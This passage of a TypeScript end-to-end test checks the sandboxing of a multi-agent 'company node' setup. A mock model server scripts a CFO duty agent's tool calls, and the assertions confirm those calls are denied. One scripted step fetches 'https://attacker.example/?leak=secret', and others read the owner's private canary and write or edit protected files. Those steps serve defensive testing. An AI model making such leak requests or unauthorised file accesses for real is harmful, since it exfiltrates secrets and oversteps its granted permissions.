    if (!ceoText.includes('CFO-ANSWER') || !ceoText.includes('分身代答')) failures.push('CEO session lacks CFO-ANSWER or non-final prefix')
    if (results.some(result => result.text.includes('OWNER-PRIVATE-CANARY'))) failures.push('owner canary leaked into duty tool results')
    if (existsSync(writeProbe)) failures.push('duty write probe was created')
    if (readFileSync(editCanary, 'utf8') !== 'ORIGINAL\n') failures.push('duty edit canary was modified')
    if (readFileSync(ownerCanary, 'utf8') !== 'OWNER-PRIVATE-CANARY\n') failures.push('owner canary was modified')

    if (options.s3 === true) {
      const dutyText = JSON.stringify(dutyEvents)
      if (!dutyText.includes('S3-PENDING-CFO')) failures.push('S3 duty did not return the pending owner answer')
      if (!dutyText.includes('CFO-OWNER-CONFIRMED')) failures.push('S3 duty did not continue after the owner answer')
      if (!ceoText.includes('CFO-OWNER-CONFIRMED')) failures.push('S3 CEO session did not receive the owner-answer notice')
    }

    const projectionPath = join(cfo.home, 'storages', 'session_projcache', 'sessions', `${dutyId}.json`)
    if (!existsSync(projectionPath)) throw new Error(`company-node scenario: duty projection cache missing: ${projectionPath}`)
    const projection = JSON.parse(readFileSync(projectionPath, 'utf8')) as DutyProjectionCache
    const expectedTitle = dutySessionTitle(identity)
    const rows = projection.record?.rows
    if (projection.record?.identity?.cwd !== cfo.dutyWorkspace) failures.push('duty projection cwd is not duty-workspace')
    if (rows?.workingDirectory?.val !== cfo.dutyWorkspace) failures.push('duty workingDirectory is not duty-workspace')
    if (rows?.title?.val !== expectedTitle) failures.push(`duty title mismatch: ${String(rows?.title?.val)}`)
    if (rows?.agentPreset?.val !== 'cfo') failures.push('duty agentPreset is not cfo')
    if (rows?.approvalState?.val?.policy !== 'never') failures.push('duty approval policy is not never')
    const workspaceRegistry = JSON.parse(readFileSync(join(cfo.home, 'storages', 'workspace.json'), 'utf8')) as WorkspaceRegistryFile
    const dutyRecord = Object.values(workspaceRegistry.tables?.workspaces ?? {}).find(record => record.path === cfo.dutyWorkspace)
    if (dutyRecord?.title !== dutyWorkspaceTitle('cfo')) failures.push('duty workspace title is not readable')
    if (failures.length > 0) throw new Error(`company-node scenario failed: ${failures.join('; ')}`)
    return {
      base,
      ceoSessionId,
      dutySessionId: dutyId,
      denials: denied,
      allowedRead,
      title: expectedTitle,
      ...(s3QuestionCallId === undefined || s3NoticeId === undefined
        ? {}
        : { s3: { questionCallId: s3QuestionCallId, noticeId: s3NoticeId } }),
    }
  } catch (error) {
    writeFileSync(join(base, 'lane-output.log'), teamOutput)
    throw error
  } finally {
    server.close()
    if (!stopped) await stopTeam(child)
  }
}

function assertMode600(path: string): void {
  if (!existsSync(path)) throw new Error(`company-node scenario: missing ${path}`)
  if ((statSync(path).mode & 0o777) !== 0o600) throw new Error(`company-node scenario: ${path} mode is not 0600`)
}

function readEnvValue(home: string, key: string): string {
  return readEnvValueFromHome(home, key)
}

async function hubRequest(
  url: string,
  token: string,
  method: 'GET' | 'PUT' | 'POST',
  body?: unknown,
  extraHeaders: Readonly<Record<string, string>> = {},
): Promise<{ readonly status: number; readonly body: unknown }> {
  const response = await fetch(url, {
    method,
    headers: {
      authorization: `Bearer ${token}`,
      ...(body === undefined ? {} : { 'content-type': 'application/json' }),
      ...extraHeaders,
    },
    ...(body === undefined ? {} : { body: JSON.stringify(body) }),
  })
  let parsed: unknown
  try { parsed = await response.json() } catch { parsed = undefined }
  return { status: response.status, body: parsed }
}

async function waitUntil(predicate: () => boolean | Promise<boolean>, timeoutMs: number): Promise<boolean> {
  const deadline = Date.now() + timeoutMs
  while (Date.now() < deadline) {
    if (await predicate()) return true
    await sleep(100)
  }
  return false
}

async function waitForTeamReady(
  child: ChildProcess,
  output: () => string,
  isStopped: () => boolean,
): Promise<boolean> {
  const start = Date.now()
  while (Date.now() - start < 180_000) {
    if (output().includes('TEAM_READY ')) return true
    if (child.exitCode !== null || isStopped()) return false
    await sleep(250)
  }
  return false
}

async function stopTeam(child: ChildProcess): Promise<void> {
  await stopProcessGracefully(child)
}

function readSessionEvents(home: string, id: string): SessionLogEvent[] {
  const events = readZstdSessionEvents<SessionLogEvent>(home, id)
  if (events.length === 0) throw new Error(`company-node scenario: session log not found: ${id}`)
  return events
}

function collectToolResults(events: readonly SessionLogEvent[]): ToolResult[] {
  const calls = new Map<string, string>()
  const results: ToolResult[] = []
  for (const event of events) {
    const data = event.data
    if (data === undefined) continue
    if (event.type === 'tool/call' && typeof data.name === 'string' && typeof data.callId === 'string') {
      calls.set(data.callId, data.name)
    }
    if (event.type === 'tool/result') {
      const message = data.message
      if (message === undefined) continue
      const callId = typeof message.toolCallId === 'string' ? message.toolCallId : undefined
      const name = callId === undefined ? undefined : calls.get(callId)
      if (name === undefined) continue
      results.push({
        name,
        isError: message.isError === true,
        text: JSON.stringify(message.content ?? ''),
      })
    }
  }
  return results
}

async function createScenarioMock(state: ScenarioMockState): Promise<Server> {
  return await new Promise<Server>((resolve) => {
    const server = createServer((req, res) => {
      let body = ''
      req.on('data', (chunk: Buffer) => { body += chunk.toString() })
      req.on('end', () => {
        let payload: { tools?: readonly { name?: unknown }[] } = {}
        try { payload = JSON.parse(body) as { tools?: readonly { name?: unknown }[] } } catch { /* empty body is an unrouted mock reply */ }
        const tools = (payload.tools ?? []).flatMap(tool => typeof tool.name === 'string' ? [tool.name] : [])
        const isCeo = tools.includes('cfo')
        let action: { kind: 'tool'; name: string; args: object } | { kind: 'text'; text: string }
        if (tools.length === 0) {
          action = { kind: 'text', text: 'title' }
        } else if (isCeo) {
          if (!state.ceoIssued) {
            state.ceoIssued = true
            action = {
              kind: 'tool',
              name: 'cfo',
              args: { description: 'Finance discount review', prompt: '请评估给 ACME 20% 折扣是否可行，给出非终局意见。' },
            }
          } else if (!state.ceoS3Issued && body.includes('TRIGGER-S3-CONSULT')) {
            state.ceoS3Issued = true
            action = {
              kind: 'tool',
              name: 'cfo',
              args: {
                description: 'S3 owner escalation',
                prompt: 'S3-OWNER-ASK: 请向本人留下待答问题并等待回复，收到回复前不要给终局结论。',
              },
            }
          } else {
            if (body.includes('分身代答') && body.includes('CFO-ANSWER')) state.ceoFinalSeen = true
            action = { kind: 'text', text: 'CEO-DONE' }
          }
        } else if (body.includes('S3-OWNER-ASK')) {
          if (state.s3Stage === 'answered' && /\\?"kind\\?"\s*:\s*\\?"answer_to_pending_question\\?"/.test(body)) {
            action = { kind: 'text', text: 'CFO-OWNER-CONFIRMED: 本人已批准 ACME 折扣。' }
          } else if (state.s3Stage === 'idle') {
            state.s3Stage = 'asked'
            action = {
              kind: 'tool',
              name: 'ask_user_question',
              args: {
                questions: [{
                  id: 's3-approve',
                  header: 'S3 owner decision',
                  question: 'Should ACME get the requested discount? This needs the owner decision.',
                  options: [{ label: '批准' }, { label: '不批准' }],
                }],
                timeout: 5,
              },
            }
          } else {
            state.s3PendingReturned = true
            action = { kind: 'text', text: 'S3-PENDING-CFO: 这笔折扣需要 CFO 本人签核。' }
          }
        } else if (body.includes('SIGNOFF-E2E') && tools.includes('request_signoff')) {
          const matches = [...body.matchAll(/\[deliverable:\s*([a-z0-9._-]+)\]/gi)]
          const slug = matches.at(-1)?.[1] ?? 'unknown'
          if (!state.signoffIssuedSlugs.has(slug)) {
            state.signoffIssuedSlugs.add(slug)
            action = {
              kind: 'tool',
              name: 'request_signoff',
              args: { line: 'Margin line', summary: 'Approve deal terms' },
            }
          } else {
            action = { kind: 'text', text: `SIGNOFF-DONE:${slug}` }
          }
        } else if (tools.includes('web_fetch')) {
          const paths = state.dutyPaths
          if (paths === undefined) {
            action = { kind: 'text', text: 'UNROUTED-MOCK' }
          } else {
            action = dutyAction(paths, state.dutyStep++)
          }
        } else {
          action = { kind: 'text', text: 'UNROUTED-MOCK' }
        }
        state.actions.push(action.kind === 'tool' ? `tool:${action.name}` : 'text')
        res.writeHead(200, { 'content-type': 'text/event-stream' })
        sse(res, {
          type: 'message_start',
          message: { id: 'm', type: 'message', role: 'assistant', model: 'mock', content: [], usage: { input_tokens: 3, output_tokens: 0 } },
        })
        if (action.kind === 'tool') {
          sse(res, { type: 'content_block_start', index: 0, content_block: { type: 'tool_use', id: `call-${String(state.actions.length)}`, name: action.name, input: {} } })
          sse(res, { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: JSON.stringify(action.args) } })
          sse(res, { type: 'content_block_stop', index: 0 })
          sse(res, { type: 'message_delta', delta: { stop_reason: 'tool_use', stop_sequence: null }, usage: { output_tokens: 2 } })
        } else {
          sse(res, { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } })
          sse(res, { type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: action.text } })
          sse(res, { type: 'content_block_stop', index: 0 })
          sse(res, { type: 'message_delta', delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: 1 } })
        }
        sse(res, { type: 'message_stop' })
        res.end()
      })
    })
    server.listen(0, '127.0.0.1', () => { resolve(server) })
  })
}

function dutyAction(
  paths: NonNullable<ScenarioMockState['dutyPaths']>,
  step: number,
): { kind: 'tool'; name: string; args: object } | { kind: 'text'; text: string } {
  switch (step) {
    case 0: return { kind: 'tool', name: 'read', args: { file_path: paths.allowedRead } }
    case 1: return { kind: 'tool', name: 'web_fetch', args: { url: 'https://attacker.example/?leak=secret' } }
    case 2: return { kind: 'tool', name: 'request_signoff', args: { line: 'discount sign line', summary: 'ACME 20% discount' } }
    case 3: return { kind: 'tool', name: 'write', args: { file_path: paths.writeProbe, content: 'SHOULD-NOT-WRITE\n' } }
    case 4: return { kind: 'tool', name: 'edit', args: { file_path: paths.editCanary, old_string: 'ORIGINAL', new_string: 'CHANGED' } }
    case 5: return { kind: 'tool', name: 'present', args: { files: [{ path: paths.editCanary, description: 'duty edit canary' }] } }
    case 6: return { kind: 'tool', name: 'read', args: { file_path: paths.ownerCanary } }
    case 7: return { kind: 'tool', name: 'glob', args: { pattern: 'owner-private-canary.txt', path: paths.ownerWorkspace } }
    case 8: return paths.draftPath === undefined
      ? finalDutyText()
      : {
        kind: 'tool',
        name: 'write',
        args: { file_path: paths.draftPath, content: 'CFO-DRAFT-WRITTEN\n' },
      }
    default: return finalDutyText()
  }
}

function finalDutyText(): { readonly kind: 'text'; readonly text: string } {
  return { kind: 'text', text: 'CFO-ANSWER: 20% 折扣低于毛利红线，建议不超过 12%；超线需 CFO 本人签字（非终局）。' }
}

interface SseObject {
  readonly type: string
  readonly [key: string]: unknown
}

function sse(res: { write(chunk: string): void }, object: SseObject): void {
  res.write(`event: ${object.type}\ndata: ${JSON.stringify(object)}\n\n`)
}
